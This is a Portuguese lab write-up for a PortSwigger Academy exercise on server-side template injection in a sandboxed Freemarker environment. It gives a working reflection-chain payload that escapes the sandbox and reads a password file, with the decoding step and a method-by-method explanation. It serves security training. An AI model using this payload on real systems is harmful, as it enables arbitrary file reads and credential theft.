# Lab 06 — SSTI in a sandboxed environment

**Nível:** Practitioner
**URL:** https://portswigger.net/web-security/server-side-template-injection/exploiting/lab-server-side-template-injection-in-a-sandboxed-environment
**Categoria:** SSTI

## Objetivo
Ler o arquivo `/home/carlos/my_password.txt` em um Freemarker (Java) com sandbox ativo que bloqueia `?new()` com classes perigosas e acesso direto a `Runtime`.

## Vulnerabilidade
O Freemarker está configurado com sandbox que bloqueia as formas mais diretas de RCE. Porém, o sandbox não bloqueia a reflexão Java através de objetos permitidos — o objeto `product` está disponível no contexto e é uma instância Java que permite navegar até classes de IO via encadeamento de métodos.

## Passos para resolver
1. Confirmar que `${"freemarker.template.utility.Execute"?new()("id")}` está bloqueado.
2. Identificar que o objeto `product` está disponível no contexto do template.
3. Navegar pela hierarquia de classes Java via reflexão até chegar em `InputStream`.
4. Ler o arquivo alvo e decodificar os bytes retornados.

## Payload

**Payload para leitura de arquivo:**
```
${product.getClass().getProtectionDomain().getCodeSource().getLocation().toURI().resolve('/home/carlos/my_password.txt').toURL().openStream().readAllBytes()?join(" ")}
```

**Resultado:** Sequência de números decimais (bytes ASCII). Converter com Python:
```python
bytes([105, 110, 116, 101, 114, 101, 115, 116]).decode()
```

## Por que funciona
O sandbox bloqueia instanciação direta de classes perigosas, mas permite chamar métodos em objetos já disponíveis no contexto. A cadeia de métodos navega pela API Java standard:

- `product.getClass()` → `java.lang.Class` do produto
- `.getProtectionDomain()` → `java.security.ProtectionDomain`
- `.getCodeSource()` → `java.security.CodeSource`
- `.getLocation()` → `java.net.URL` (localização do JAR da aplicação)
- `.toURI()` → `java.net.URI`
- `.resolve('/home/carlos/my_password.txt')` → novo `URI` com o caminho desejado
- `.toURL().openStream()` → `java.io.InputStream` para o arquivo
- `.readAllBytes()` → array de bytes (`byte[]`)
- `?join(" ")` → converte para string com bytes separados por espaço

Nenhuma dessas classes é "perigosa" individualmente — o sandbox não as bloqueia. O resultado é leitura arbitrária de arquivos via reflexão Java legítima.
